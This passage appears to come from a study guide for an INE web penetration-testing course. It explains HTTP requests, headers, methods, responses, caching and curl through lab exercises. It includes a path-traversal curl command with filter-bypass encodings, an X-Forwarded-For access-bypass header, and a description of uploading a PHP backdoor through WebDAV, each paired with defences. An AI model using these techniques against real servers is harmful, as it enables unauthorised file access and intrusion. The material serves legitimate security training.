cursor down, and `\r\n` together is the same as pressing enter.

Think of a form letter. The first line says what the letter is. The next block
lists the reference numbers and the sender. A blank line ends the covering
note. Everything after that is the enclosure. If you lose the blank line, the
reader treats the enclosure as more reference numbers, and the letter breaks.

The technical detail is that the blank line is a delimiter, not formatting.
The parser reads lines until it finds an empty line, and everything before
that is headers. Everything after is the body, and its length is set by
`Content-Length` or by chunked encoding. That is why request smuggling exists:
if two parsers disagree about where the body starts or ends, one of them will
read the next request as part of this one.

**How it works.**

```text
REQUEST                          RESPONSE
-----------------------------    -----------------------------
REQUEST LINE\r\n                 STATUS LINE\r\n
HEADERS\r\n                      HEADERS\r\n
\r\n                             \r\n
MESSAGE BODY\r\n                 MESSAGE BODY\r\n
```

The four parts, in order:

1. The start line. For a request it is method, path, version. For a response
   it is version, status code, reason phrase.
2. The headers. One `Name: Value` pair per line, until the blank line.
3. The blank line. A single `\r\n` on its own, which ends the headers.
4. The body. Optional, and its presence is declared by a header.

**Hands-on.** The blank line is easy to prove. Send a request with a body and
no `Content-Length`, and watch the server ignore the body.

```bash
printf 'POST /login.php HTTP/1.1\r\nHost: demo.ine.local\r\n\r\nname=john' \
 | nc demo.ine.local 80
```

Part by part:

- The request line says `POST` and the path.
- `Host` is present, as HTTP/1.1 requires.
- The blank line ends the headers immediately, so there is no
  `Content-Length`.
- `name=john` follows the blank line, so it is body bytes with no declared
  length.

Sample output shape:

```text
HTTP/1.1 411 Length Required
Date: Tue, 23 Jul 2024 10:37:31 GMT
Server: Apache
Content-Length: 0
```

How to read it: `411` means the server wanted a `Content-Length` and did not
get one. The body was sent, but the server had no way to know how many bytes
belonged to it, so it refused. Add `Content-Length: 9` and the same request is
accepted. That is the framing rule in one experiment.

Variations:

- `Content-Length: 9` declares nine bytes, which is exactly `name=john`.
- `Transfer-Encoding: chunked` declares the length in chunks instead, which is
  the header behind most request smuggling findings.
- A `GET` with a body is legal but unusual, and some servers ignore the body
  entirely, which is a useful difference to test.

Mistakes:

- Counting the newline in `Content-Length`. The length is the body bytes only,
  not the blank line before it.
- Mixing `Content-Length` and `Transfer-Encoding` in one request. That
  combination is exactly what smuggling attacks abuse, and a hardened server
  rejects it.

**Worked example.** The module's login capture shows `Content-Length: 27` and
then `upload completely sent off: 27 bytes`. The body is
`name=john&password=password`, which is 27 characters. The server read the
length, read exactly 27 bytes, and parsed them as a form. Every number in that
exchange agrees, which is what a well-formed message looks like.

**Lab question angle.** Expect a question that asks what separates headers
from the body. The answer is the blank line. Expect a second question that
asks how the server knows the body length. The answer is `Content-Length`, or
`Transfer-Encoding: chunked` when the length is not known in advance.

**Why it works and how defenders stop it.** The shape works because it is
unambiguous when both ends follow the same rules. Defenders enforce one
interpretation: reject requests with both `Content-Length` and
`Transfer-Encoding`, reject conflicting duplicate headers, and put a proxy in
front that normalizes the message before the application sees it.

**Memory aid.** Start line, headers, blank line, body. The blank line is the
hinge.

### 3.17 The Request Line

**In one line.** The request line is three fields on one line: what you want
to do, what you want it done to, and which version of the protocol you speak.

**Theory plus analogy.** The course says the request line is the first line of
an HTTP request and contains three components. The HTTP method, such as GET,
POST, PUT or DELETE, indicates the type of request. The URL, meaning the
address of the resource the client wants, identifies the target. The HTTP
version, such as HTTP/1.1, states the protocol version.

Think of a bank slip. The first box is the transaction type: deposit,
withdrawal, transfer. The second box is the account. The third box is the form
version, which tells the clerk which rules apply. Get any of the three wrong
and the slip is rejected, even if the amount is correct.

The technical detail worth knowing is that the second field is a path, not a
full URL, when the request goes to an origin server. `GET / HTTP/1.1` sends
the path `/`. The full URL form appears when a client talks to a proxy:
`GET http://host/ HTTP/1.1`. That difference matters because a proxy and an
origin server may parse the same request differently, which is the basis of
several request-routing attacks.

The third field matters because version changes the rules. HTTP/1.0 has no
required `Host` header and closes the connection after each response.
HTTP/1.1 requires `Host` and keeps the connection open. A server that accepts
`HTTP/1.0` from a client that then sends 1.1-style requests is a server with
two rule sets, and two rule sets are a bug.

**How it works.**

1. The method comes first, in uppercase, and it is a single token.
2. A single space separates the method from the target.
3. The target is the path and query string, or a full URL for a proxy.
4. A single space separates the target from the version.
5. The version is `HTTP/` followed by a major and minor number.
6. The line ends with `\r\n`.

**Hands-on.** The request line is the easiest part of HTTP to manipulate,
because it is plain text. Changing the target is how you test a path.

```bash
curl -s -o /dev/null -w "%{http_code}\n" \
 "http://target.ine.local/view_file?file=../../../../flag.txt"
```

Part by part:

- The target is `/view_file` with a query string `file=...`.
- `../` is a parent directory reference. Four of them climb from the web root
  to the filesystem root.
- `flag.txt` is the file the CTF brief says is in the root directory.
- `-w "%{http_code}\n"` prints the status so you can see whether the server
  accepted the path.

Sample output:

```text
200
```

How to read it: `200` means the server returned the file. The request line
carried a path the developer did not intend, and the application passed it to
the filesystem without checking. That is path traversal, and it lives entirely
in the second field of the request line.

Variations:

- `curl --path-as-is` stops `curl` from normalizing `../` before sending it,
  which is required when you want the server to see the raw path.
- `%2e%2e%2f` is the URL-encoded form of `../`, which bypasses filters that
  look for the literal string.
- `....//` is a filter bypass that becomes `../` after one pass of stripping.

Mistakes:

- Forgetting `--path-as-is`. Modern `curl` collapses `../` on the client side,
  so the server never sees the traversal and the test looks negative.
- Assuming a `200` means the file was read. Check the body. Some applications
  return a friendly error page with a 200 status.

**Worked example.** On page 35 the course requests
`target.ine.local/view_file?file=../../../../flag.txt` and the page returns
`FLAG1_556aa9542f7d436498429d6e1fa6a230`. The request line is the whole
attack. No header was changed, no body was sent, and no tool was needed beyond
a browser address bar. That is why the request line is worth memorizing: it is
the smallest unit of a web attack.

**Lab question angle.** Expect a question that shows a request line and asks
which field is the method, which is the target, and which is the version.
Expect a second question that asks what the target looks like when a proxy is
involved. The answer is a full URL instead of a path.

**Why it works and how defenders stop it.** The request line works because it
is simple and unambiguous. Defenders stop path traversal by resolving the
requested path against a fixed base directory and rejecting anything that
escapes it, by never passing user input to a filesystem call, and by running
the web process with rights that cannot read sensitive files even if the path
check fails.

**Memory aid.** Method, target, version. Three fields, two spaces, one line.

### 3.18 Request Headers

**In one line.** Headers are the metadata of a request, and each one is a
`Name: Value` pair that tells the server something about the client, the
target, or the content.

**Theory plus analogy.** The course lists five common request headers.
`User-Agent` describes the client making the request, usually the browser and
its version. `Host` is the hostname of the server. `Accept` lists the media
types the client can handle. `Authorization` carries credentials when
authentication is required. `Cookie` carries information stored on the client
and sent back with each request. It then covers three more in detail:
`Accept-Encoding`, which restricts the content encoding acceptable in the
response; `Connection`, which with `keep-alive` reuses the connection; and the
`Host` header again, because it is what allows one IP to host many sites.

Think of a courier parcel. The address label is `Host`. The sender details are
`User-Agent`. The handling instructions are `Accept` and `Accept-Encoding`. The
signature required is `Authorization`. The loyalty card inside is `Cookie`.
The courier reads the labels, not the contents.

The technical detail is that headers are where most web attacks hide, because
developers validate the body and forget the headers. A `Host` header that the
application trusts becomes host header injection, which leads to password
reset poisoning and cache poisoning. A `User-Agent` that is written into a log
without encoding becomes log injection. An `X-Forwarded-For` that is trusted
becomes an authentication bypass on any application that believes it.

The `Host` header deserves its own sentence. Before HTTP/1.1, one IP address
served one site. With `Host`, one IP serves many, and the server picks the
site from the header. That is why a request to an IP address with an
unexpected `Host` can return a different application, and why virtual host
enumeration is a standard recon step.

**How it works.**

1. The client sends `Host` first, because HTTP/1.1 requires it.
2. It sends `User-Agent`, `Accept` and `Accept-Encoding` to describe itself.
3. It sends `Cookie` if it has one for that host.
4. It sends `Authorization` if the endpoint requires credentials.
5. It sends `Connection: keep-alive` to reuse the socket.
6. The server reads the headers it cares about and ignores the rest.

**Hands-on.** The `Host` header is the one to practise, because it changes
which application answers. Send the same request with two different hosts.

```bash
curl -s -o /dev/null -w "%{http_code} %{size_download}\n" \
 -H "Host: demo.ine.local" http://192.230.225.3/
```

Part by part:

- `-H "Host: ..."` replaces the `Host` header that `curl` would have sent.
- The URL uses the IP address, so the only thing that names the site is the
  header.
- `-w` prints the status and the body size, which is how you tell two
  different applications apart.

Sample output shape:

```text
200 4408
```

How to read it: a `200` with a body size means the server recognised the host
and served that site. Change the host to a name that does not exist and the
same IP returns a different status or a default page. That difference is the
proof that the server is virtual-hosting, and it is the first step of vhost
enumeration.

Variations:

- `-H "Host: nonexistent.local"` tests the default vhost, which is often an
  admin interface or a staging site.
- `-H "X-Forwarded-For: 127.0.0.1"` tests whether the application trusts a
  proxy header for its access control.
- `-H "Accept-Encoding: gzip"` asks for compression, which is how you test
  whether a compression side channel exists.

Mistakes:

- Sending `Host` with a port when the server expects none, or the reverse. The
  header must match what the virtual host configuration expects.
- Assuming `curl` sends a browser `User-Agent`. It sends `curl/8.x`, which is
  a fingerprint that some WAFs block immediately.

**Worked example.** On page 27 the course sends `curl -v -A "aniket" -X OPTIONS
aniketpandey.tech`. The `-A` flag sets the `User-Agent` to `aniket`, and the
capture shows `User-Agent: aniket` in the request. The server, Vercel,
answered `HTTP/1.0 308 Permanent Redirect` with `Location:
https://aniketpandey.tech/` and `server: Vercel`. Two headers told the whole
story: the client identified itself, and the server identified itself and
forced HTTPS.

**Lab question angle.** Expect a question that asks which header lets one IP
host many sites. The answer is `Host`. Expect a second question that asks
which header carries a session. The answer is `Cookie`, and the response
header that set it is `Set-Cookie`.

**Why it works and how defenders stop it.** Headers work because they are a
flexible extension point. That flexibility is the risk: any header the
application reads is input. Defenders validate the `Host` against a known list,
never trust `X-Forwarded-For` unless a trusted proxy set it, encode anything
written to a log, and strip headers they do not use at the edge.

**Memory aid.** Host names the site. User-Agent names the client. Accept names
the format. Cookie names you. Authorization proves you.

### 3.19 HTTP Methods

**In one line.** The method is the verb of the request, and the seven methods
split into safe reads, state-changing writes, and capability queries.

**Theory plus analogy.** The course gives a table of seven methods. `GET`
retrieves data and does not modify state, and it is safe and idempotent.
`POST` submits data for processing, usually in the body, and it can change
state and is not idempotent. `PUT` updates or creates a resource at the URL,
replacing the whole resource. `DELETE` removes the resource. `PATCH` applies
partial modifications. `HEAD` is `GET` without the body. `OPTIONS` reports the
communication options available for the resource.

Think of a filing cabinet. `GET` reads a file. `POST` adds a new file to a
tray. `PUT` replaces a file with a new version. `PATCH` edits one line of a
file. `DELETE` removes a file. `HEAD` reads the label without opening the
drawer. `OPTIONS` asks the clerk which operations are allowed.

The technical detail is the pair of words safe and idempotent, because they
are examined and they are not the same thing. Safe means the request does not
change server state, so `GET`, `HEAD` and `OPTIONS` are safe. Idempotent means
repeating the request produces the same result as sending it once, so `GET`,
`PUT`, `DELETE`, `HEAD` and `OPTIONS` are idempotent, while `POST` and `PATCH`
are not. `PUT` is idempotent because replacing a resource twice leaves it in
the same state. `POST` is not, because submitting an order twice creates two
orders.

The security consequence is direct. A `GET` that changes state can be
triggered by an image tag, which is cross-site request forgery. A `DELETE`
that requires no confirmation and no token can be triggered the same way. That
is why the method matters: it tells you what a single request can do, and
therefore what a single forged request can do.

**How it works.**

| Method | Function |
|---|---|
| GET | Reads a resource. Safe and idempotent, no state change |
| POST | Submits data for processing. Changes state, not idempotent |
| PUT | Creates or replaces a resource at the URL |
| DELETE | Removes the resource at the URL |
| PATCH | Applies partial changes to a resource |
| HEAD | Same as GET but returns headers only |
| OPTIONS | Reports the methods and options the resource allows |

**Hands-on.** `OPTIONS` is the cheapest method to test, because it asks the
server to describe itself. The module uses it twice.

```bash
curl -s -X OPTIONS -D - -o /dev/null http://192.191.151.3/
```

Part by part:

- `-X OPTIONS` sets the method explicitly.
- `-D -` prints the response headers.
- `-o /dev/null` discards the body, which is empty for `OPTIONS`.

Sample output from the module:

```text
HTTP/1.1 200 OK
Date: Tue, 25 Jul 2023 22:57:46 GMT
Server: Apache
X-Powered-By: PHP/5.5.9-1ubuntu4.25
Allow: GET,HEAD,OPTIONS
Content-Length: 0
Content-Type: text/html
```

How to read it: `Allow: GET,HEAD,OPTIONS` is the answer to the question. The
root path accepts three methods and nothing else. No `POST`, no `PUT`, no
`DELETE`. Now compare with the uploads directory on page 30, where the same
request returned `Allow: OPTIONS, GET, HEAD, POST, DELETE, TRACE, PROPFIND,
PROPPATCH, COPY, MOVE, LOCK, UNLOCK`. That list is WebDAV, and it is a
completely different risk profile.

Variations:

- `-X TRACE` tests whether the server echoes the request back, which is a
  cross-site tracing risk when combined with older browsers.
- `-X DELETE` on a known file tests whether deletion is authorized, which is
  only safe on a lab target you own.
- `-X PUT` with `--upload-file` tests write access, which is the upload path
  the module demonstrates.

Mistakes:

- Using `-X GET` with `-d`. `curl` will send a body with a `GET`, and some
  servers will process it, which is not the same as a normal `GET`.
- Assuming `Allow` is complete. Some servers list only the methods they
  implement in the current handler, and a proxy in front may add or remove
  methods.

**Worked example.** The two `OPTIONS` captures in the module are the best
comparison in the deck. The root path returns `Allow: GET,HEAD,OPTIONS`, which
is a read-only web root. The `/uploads/` path returns a WebDAV method list
including `PUT`, `DELETE`, `COPY`, `MOVE`, `LOCK` and `UNLOCK`. The second list
is why the course can upload a PHP backdoor with `curl --upload-file` and then
execute it. One header, one finding, one shell.

**Lab question angle.** Expect a question that asks which methods are safe and
which are idempotent. Safe: `GET`, `HEAD`, `OPTIONS`. Idempotent: those three
plus `PUT` and `DELETE`. Expect a second question that asks which method
reveals what a server allows. The answer is `OPTIONS`, read through the
`Allow` header.

**Why it works and how defenders stop it.** Methods work because they let one
protocol express many operations. Defenders restrict them: disable `PUT`,
`DELETE`, `TRACE` and WebDAV on any server that does not need them, require a
CSRF token on state-changing requests, and never let a `GET` change state.
That last rule alone removes a large class of cross-site request forgery.

**Memory aid.** GET reads, POST adds, PUT replaces, PATCH edits, DELETE
removes, HEAD peeks, OPTIONS asks.

### 3.20 A Real Request, Header by Header

**In line.** The Google request on page 20 is the reference example, and every
line of it has a job you can name.

**Theory plus analogy.** The course takes the request a browser sends when you
navigate to `www.google.com` and walks through it header by header. The
request line is `GET / HTTP/1.1`. `Host: www.google.com` names the site.
`User-Agent` identifies the browser. `Accept` lists the formats the browser
can handle. `Accept-Encoding: gzip, deflate` says it can decompress. And
`Connection: keep-alive` asks to reuse the socket.

Think of a formal letter to a company. The first line says what you want. The
address block says which office. The reference line says who you are. The
enclosures line says what you can accept back. The reply-paid envelope says
how to answer. Every line is short, and every line changes what happens.

The technical detail is that this request is a fingerprint. The `User-Agent`
string `Mozilla/5.0 (Windows NT 6.1; WOW64; rv:36.0) Gecko/20100101
Firefox/36.0` names the operating system, the architecture, the browser and
the exact version. A server, a WAF or an analytics platform can identify the
client from that string alone. That is why user-agent filtering exists, and
why changing it is the first thing many testers do.

**How it works.**

```text
GET / HTTP/1.1
Host: www.google.com
User-Agent: Mozilla/5.0 (Windows NT 6.1; WOW64; rv:36.0)
 Gecko/20100101 Firefox/36.0
Accept: text/html,application/xhtml+xml
Accept-Encoding: gzip, deflate
Connection: keep-alive
```

Line by line:

1. `GET / HTTP/1.1` asks for the root path using HTTP/1.1.
2. `Host: www.google.com` names the virtual host, which is how one IP serves
   many Google properties.
3. `User-Agent` identifies the client: Windows 7, 64-bit, Firefox 36.
4. `Accept` says the client prefers HTML and XHTML.
5. `Accept-Encoding` says the client can decompress gzip and deflate.
6. `Connection: keep-alive` asks to keep the TCP connection open.

**Hands-on.** The same request can be sent with `curl`, and the differences
are instructive. `curl` sends its own user agent and its own accept header,
which is why a site can tell the two apart.

```bash
curl -s -v http://192.191.151.3/ 2>&1 | grep -E "^[<>]"
```

Part by part:

- `-v` prints the request and response with `>` and `<` prefixes.
- `2>&1` sends the verbose output, which goes to standard error, into the
  pipe.
- `grep -E "^[<>]"` keeps only the protocol lines.

Sample output, from the module's capture:

```text
> GET / HTTP/1.1
> Host: 192.191.151.3
> User-Agent: curl/7.67.0
> Accept: */*
< HTTP/1.1 200 OK
< Date: Tue, 25 Jul 2023 22:51:47 GMT
< Server: Apache
< X-Powered-By: PHP/5.5.9-1ubuntu4.25
< Content-Length: 4408
< Content-Type: text/html
```

How to read it: `curl` sent three headers, not six. It did not send
`Accept-Encoding`, so the response is uncompressed. It sent `Accept: */*`,
which means "anything", so the server chose HTML. It sent `User-Agent:
curl/7.67.0`, which is an honest fingerprint and an easy block. Every
difference between this request and the Google one is a decision the client
made.

Variations:

- `-A "Mozilla/5.0"` sets the user agent, which is how you test whether a
  filter is keyed on it.
- `-H "Accept-Encoding: gzip"` adds compression, which is how you test
  compression handling.
- `-H "Connection: close"` disables reuse, which makes each request
  independent and easier to read in a proxy.

Mistakes:

- Forgetting that `-v` writes to standard error. Without `2>&1` the pipe sees
  nothing.
- Assuming the response headers are complete. A proxy may add, remove or
  rewrite headers between the server and you.

**Worked example.** Compare the Google request with the lab request. Google
gets six headers because a browser sends them. The lab gets three because
`curl` sends only what it needs. Both are valid HTTP/1.1, and both produce a
`200 OK`. The lesson is that the protocol defines a minimum, not a standard
set, and the gap between the minimum and the browser's set is where a tester
has room to work.

**Lab question angle.** Expect a question that shows a request and asks which
header names the target site. The answer is `Host`. Expect a second question
that asks which header tells the server the client can handle compression.
The answer is `Accept-Encoding`.

**Why it works and how defenders stop it.** The header set works because it
lets a client describe itself precisely. Defenders use that description for
routing, caching and blocking, and they must not trust it for authorization.
A `User-Agent` is a claim, not a fact, and anything that gates access on a
claim is one header away from bypass.

**Memory aid.** Six headers, six jobs: host, agent, accept, encoding,
connection, and the request line above them.

### 3.21 Response Components and a Real Response

**In one line.** A response is a status line, headers that describe the body,
and the body itself, and the status line is the first thing you read.

**Theory plus analogy.** The course lists four common response headers.
`Content-Type` is the media type of the body, such as `text/html` or
`application/json`. `Content-Length` is the size of the body in bytes.
`Set-Cookie` sets a cookie on the client for later requests. `Cache-Control`
carries caching directives. The response body is the actual content, which for
an HTML page is the HTML markup.

It then shows a real response, reproduced here as the slide shows it:

```text
HTTP/1.1 200 OK
Date: Fri, 13 Mar 2015 11:26:05 GMT
Cache-Control: private, max-age=0
Content-Type: text/html; charset=UTF-8
Content-Encoding: gzip
Server: gws
Content-Length: 258

<PAGE CONTENT>
```

The last line stands for the body, which the slide omits because it is not
relevant to the header discussion.

Think of a parcel delivery note. The first line says whether the delivery
succeeded. The next lines say what is inside, how heavy it is, and when it was
sent. The contents are the parcel. If the note says "3 kg" and the parcel
weighs 30, something is wrong, and that mismatch is a security signal.

The technical detail is that the status line has three parts: the version, a
three-digit code, and a reason phrase. The first digit is the class. `1xx` is
informational, `2xx` is success, `3xx` is redirection, `4xx` is a client
error, and `5xx` is a server error. The reason phrase is decoration and can be
anything, so never parse it. The code is the fact.

The second detail is that `Content-Length` and `Content-Encoding` interact.
`Content-Length: 258` with `Content-Encoding: gzip` means 258 bytes of
compressed data, not 258 bytes of HTML. If you read the raw bytes and try to
parse them as text, you get garbage. That is not corruption, it is
compression, and `curl --compressed` handles it.

**How it works.**

1. The server writes the status line: version, code, reason.
2. It writes headers, one per line, until a blank line.
3. It writes the body, whose length is declared or chunked.
4. The client reads the status, then the headers, then the body.
5. It acts on the code first, then on the headers, then on the body.

**Hands-on.** The status code is the fastest triage signal in web testing, and
`curl` can print it alone.

```bash
curl -s -o /dev/null -w "%{http_code} %{size_download} %{content_type}\n" \
 http://192.191.151.3/
```

Part by part:

- `-o /dev/null` discards the body.
- `%{http_code}` is the status code.
- `%{size_download}` is the number of body bytes received.
- `%{content_type}` is the `Content-Type` header value.

Sample output shape:

```text
200 4408 text/html
```

How to read it: `200` means success, `4408` matches the `Content-Length` the
module captured, and `text/html` confirms the body is a page. If the size were
`0`, the page would be empty despite the `200`, which is a common pattern for
an application that returns success and does nothing.

Variations:

- `-w "%{http_code} %{redirect_url}\n"` shows where a `3xx` points.
- `-w "%{time_total}\n"` shows how long the request took, which is how you
  spot a blind injection that delays the response.
- `-w "%{num_redirects}\n"` counts the hops, which is useful when a login
  bounces through three pages.

Mistakes:

- Reading only the code. A `200` with a login page body means you are not
  authenticated, even though the code says success.
- Ignoring `Content-Type`. A response that claims `text/html` but contains
  JSON is a sign of a misconfigured route or an error handler.

**Worked example.** The Google response on page 23 is a model of a clean
response. `200 OK` says success. `Date` says when. `Cache-Control: private,
max-age=0` says the response is for one user and must be revalidated every
time, which is right for a personalised page. `Content-Type: text/html;
charset=UTF-8` says the body is HTML in UTF-8. `Content-Encoding: gzip` says
it is compressed. `Server: gws` says Google Web Server, a custom banner that
reveals nothing useful. `Content-Length: 258` says how many compressed bytes
follow. Every header is doing one job, and none of them leaks a version.

**Lab question angle.** Expect a question that gives a status code and asks
what it means. `200` success, `301` and `308` permanent redirect, `302` and
`307` temporary redirect, `401` unauthenticated, `403` forbidden, `404` not
found, `500` server error. Expect a second question that asks which header
tells you the body format. The answer is `Content-Type`.

**Why it works and how defenders stop it.** Responses work because they are
self-describing, which is what makes caching, proxying and client rendering
possible. Defenders reduce what the response says: remove version banners,
use generic error pages, set `no-store` on authenticated content, and never
echo a stack trace. A response is a description of the server, and every
description is intelligence.

**Memory aid.** Status, headers, body. Read the code first, the type second,
the content third.

### 3.22 Cache-Control Directives

**In one line.** `Cache-Control` tells every cache between the server and the
user whether it may store the response, and getting it wrong leaks one user's
page to another.

**Theory plus analogy.** The course explains that cache headers let the
browser and the server agree about caching rules. They let the server instruct
clients how long a response may be cached and under what conditions it must be
revalidated. That improves performance by reducing unnecessary requests. It
then gives five directives. `Public` allows any intermediary cache to store
the response and share it across users. `Private` marks it for one user only.
`no-cache` allows storage but requires revalidation before use. `no-store`
forbids storage entirely. `max-age=<SECONDS>` sets how long the response stays
fresh.

Think of a photocopier in an office. `Public` means anyone may copy the
document and hand it out. `Private` means only the addressee may keep a copy.
`no-cache` means you may keep it but must check with the author before using
it. `no-store` means do not copy it at all. `max-age` means the copy is good
for an hour and then you must ask again.

The technical detail that matters for security is the difference between
`no-cache` and `no-store`, because they are constantly confused. `no-cache`
does not mean "do not cache". It means "cache, but revalidate before every
use". `no-store` means "do not write it to disk or memory at all". For a page
containing personal data, `no-store` is the correct directive, and `no-cache`
alone leaves a copy on disk.

The second detail is that a shared cache is a shared risk. A CDN or a reverse
proxy that caches a `200` response for an authenticated page will serve that
page to the next user who asks for the same URL. That is cache poisoning or
cache deception, depending on the direction, and it is one of the highest
impact web bugs because it needs no authentication at all.

**How it works.**

| Directive | Meaning |
|---|---|
| Public | Any cache may store it and share it across users |
| Private | Only the end user's cache may store it |
| no-cache | May store, but must revalidate before each use |
| no-store | Must not store any part of the response |
| `max-age=<SECONDS>` | Fresh for this many seconds, then revalidate |

**Hands-on.** The directive is visible in every response, and the module's lab
host sets a strict one. Read it before you read anything else.

```bash
curl -s -D - -o /dev/null http://192.191.151.3/ \
 | grep -iE "^(cache-control|pragma|expires)"
```

Part by part:

- `-D -` prints the response headers.
- `grep -iE` filters the three caching headers.
- `Pragma` and `Expires` are the HTTP/1.0 equivalents, and they often appear
  alongside the modern header.

Sample output from the module:

```text
Expires: Thu, 19 Nov 1981 08:52:00 GMT
Cache-Control: no-store, no-cache, must-revalidate
Pragma: no-cache
```

How to read it: `Expires` is set to a date in 1981, which is the standard way
of saying "already expired". `no-store` forbids storage. `no-cache` requires
revalidation. `must-revalidate` forbids serving a stale copy. `Pragma:
no-cache` covers HTTP/1.0 clients. Four headers saying the same thing, which
is what a PHP session page should say.

Variations:

- `curl -s -D - -o /dev/null http://host/static/app.js | grep -i cache` on a
  static asset usually shows `public, max-age=31536000`, which is correct for
  a versioned file.
- `curl -s -D - -o /dev/null -H "Cache-Control: no-cache" http://host/`
  simulates a browser forcing revalidation.
- A proxy such as Burp Suite shows whether an intermediary added its own
  caching header, which is how you find a CDN that ignores the origin.

Mistakes:

- Reading `no-cache` as "not cached". It is cached, and that is the point of
  the directive.
- Assuming the header is honoured. A misconfigured CDN can cache a `no-store`
  response, and that misconfiguration is the finding.

**Worked example.** The module's lab host returns `Cache-Control: no-store,
no-cache, must-revalidate` on the login page and on the root page. That is
correct for a session-bearing application. Now imagine the same application
behind a CDN that caches by URL and ignores the header. The next visitor to
`/` receives the previous visitor's page, including their `PHPSESSID` if it
was rendered into the HTML. Nothing in the application is broken. The cache
configuration is.

**Lab question angle.** Expect a question that asks the difference between
`no-cache` and `no-store`. The answer is that `no-cache` stores and
revalidates, while `no-store` never stores. Expect a second question that asks
which directive is correct for a page with personal data. The answer is
`no-store`, usually with `private` for defence in depth.

**Why it works and how defenders stop it.** Caching works because most
responses are the same for everyone, and re-fetching them wastes bandwidth.
Defenders mark anything personalised as `private, no-store`, version static
assets so they can be cached forever, and configure the CDN to respect the
origin's headers rather than override them.

**Memory aid.** Public shares, private keeps, no-cache revalidates, no-store
forbids, max-age expires.

### 3.23 Reading HTTP with curl

**In one line.** `curl` is the microscope of this module: it shows the exact
request and the exact response, with no browser in between.

**Theory plus analogy.** The course uses `curl` for five captures. A verbose
`GET` against the lab host, a `HEAD` with `-I`, an `OPTIONS` with `-X`, an
`OPTIONS` with a custom user agent against a real domain, and a `POST` against
a login form. Each one demonstrates a different part of the protocol.

Think of a telephone with a recording function. A browser is a phone that only
plays the call. `curl` is a phone that shows you the dialled number, the
ringing, the answer, and every word in both directions. When something goes
wrong, you want the recording, not the conversation.

The technical detail is the two output streams. `curl -v` writes the protocol
trace to standard error, prefixed with `>` for sent lines and `<` for received
lines, and `*` for connection events. The body goes to standard output. That
separation is why `2>&1` appears in so many examples: without it, the trace
and the body end up in different places.

The second detail is that `-v` shows the request as `curl` built it, not as
you imagined it. That is how you discover that `-d` implies `POST`, that
`-X GET -d` sends a body with a `GET`, and that `curl` adds its own
`User-Agent` and `Accept` headers whether you asked or not.

**How it works.**

1. `curl` parses the URL into scheme, host, port and path.
2. It resolves the host and opens a TCP connection.
3. It builds the request from the flags: method, headers, body.
4. It sends the request and reads the response.
5. It writes the body to standard output and the trace to standard error.
6. It exits with a status code that reflects the transfer, not the HTTP code.

**Hands-on.** The five captures in the module, in the order they appear.

A verbose `GET`:

```bash
curl -v http://192.191.151.3/
```

A `HEAD`, which is `GET` without the body:

```bash
curl -I http://192.191.151.3/
```

An `OPTIONS`, which asks what the path allows:

```bash
curl -v -X OPTIONS http://192.191.151.3/
```

An `OPTIONS` with a custom user agent against a real domain:

```bash
curl -v -A "aniket" -X OPTIONS aniketpandey.tech
```

A `POST` against a login form:

```bash
curl -X POST demo.ine.local/login.php \
 -d "name=john&password=password" -v
```

Part by part:

- `-v` is verbose. It prints the request, the response headers and the
  connection events.
- `-I` sends `HEAD`. It is the short form of `--head`.
- `-X` sets the method explicitly. `curl` warns when the method is already
  implied, as it does for `POST` with `-d`.
- `-A` sets `User-Agent`. It is the short form of `--user-agent`.
- `-d` sends a form-encoded body and implies `POST`.

Sample output from the `OPTIONS` capture on page 26:

```text
> OPTIONS / HTTP/1.1
> Host: 192.191.151.3
> User-Agent: curl/7.67.0
> Accept: */*
< HTTP/1.1 200 OK
< Server: Apache
< Allow: GET,HEAD,OPTIONS
< Content-Length: 0
```

How to read it: the `>` block is what `curl` sent. The `<` block is what came
back. `Allow: GET,HEAD,OPTIONS` is the answer to the question, and
`Content-Length: 0` confirms there is no body. Three lines of output answered
"what can I do to this path?".

Variations:

- `-i` includes the response headers in the body output, which is easier to
  read than `-v` when you do not need the request.
- `--compressed` asks for and decompresses gzip, which fixes the garbage you
  get from a compressed response.
- `-k` ignores certificate errors, which is only acceptable on a lab target.
- `--path-as-is` stops `curl` from normalizing `../`, which is required for
  path traversal tests.

Mistakes:

- Piping `curl -v` output and losing the trace, because it went to standard
  error. Add `2>&1`.
- Using `-X POST` with `-d` and wondering about the warning. The warning is
  harmless, and the request is correct.
- Using `-k` on a real engagement. It hides a certificate problem that may be
  the finding.

**Worked example.** The `POST` capture on page 28 is the most instructive of
the five. `curl` sends `Content-Length: 27`, `Content-Type:
application/x-www-form-urlencoded`, and the body `name=john&password=password`.
The server answers `302 Found` with `Location: /index.php` and two
`Set-Cookie` headers. In one command you have tested a login, captured a
session, and confirmed the redirect. A browser would have shown you the
resulting page and hidden all of it.

**Lab question angle.** Expect a question that asks which `curl` flag sends a
`HEAD` request. The answer is `-I`. Expect a second question that asks which
flag shows the request and response headers. The answer is `-v`, or `-i` for
the response only.

**Why it works and how defenders stop it.** `curl` works because HTTP is text
and the client is transparent. Defenders cannot stop a client from being
honest, so they watch for the fingerprints: a `curl` user agent, a missing
`Accept-Language`, an unusual method, or a request rate no browser produces.
That is why changing the user agent is the first evasion step and why
detection does not depend on it.

**Memory aid.** `-v` shows both sides. `-I` asks for headers. `-X` changes the
verb. `-d` sends a body. `-A` changes the name tag.

### 3.24 PUT, DELETE and WebDAV

**In one line.** `PUT` writes a file to the server and `DELETE` removes one,
and when both are enabled on a directory you have a file manager with no login.

**Theory plus analogy.** The course demonstrates a `PUT` upload and a `DELETE`
in the same lab. The `PUT` step creates `hello.txt` locally and sends it to
`/uploads/` with `curl --upload-file`. The `DELETE` step sends a raw request
from a proxy with the method set to `DELETE` and the path
`/uploads/hello.txt`. The `OPTIONS` capture on the next page shows why both
work: the directory advertises `DAV: 1,2` and an `Allow` list that includes
`PUT`, `DELETE`, `COPY`, `MOVE`, `LOCK` and `UNLOCK`.

Think of a shared drive with no permissions. Anyone who can reach it can drop
a file in, rename it, copy it, or delete it. WebDAV is that shared drive,
spoken over HTTP, and it is enabled by default on more servers than anyone
expects.

The technical detail is that WebDAV is a set of extensions to HTTP, defined in
RFC 4918, that adds methods for authoring content. `PROPFIND` lists
properties, `PROPPATCH` sets them, `MKCOL` creates a collection, `COPY` and
`MOVE` do what they say, and `LOCK` and `UNLOCK` manage concurrency. When a
server returns `DAV: 1,2`, it supports version 1 and version 2 of the
protocol, which means the full authoring set is available.

The security consequence is direct. A WebDAV directory with write access and
script execution is remote code execution with two requests. That is exactly
what the module does next.

**How it works.**

1. `OPTIONS` on the directory returns `DAV` and `Allow`.
2. `PUT` with a local file writes it to the directory.
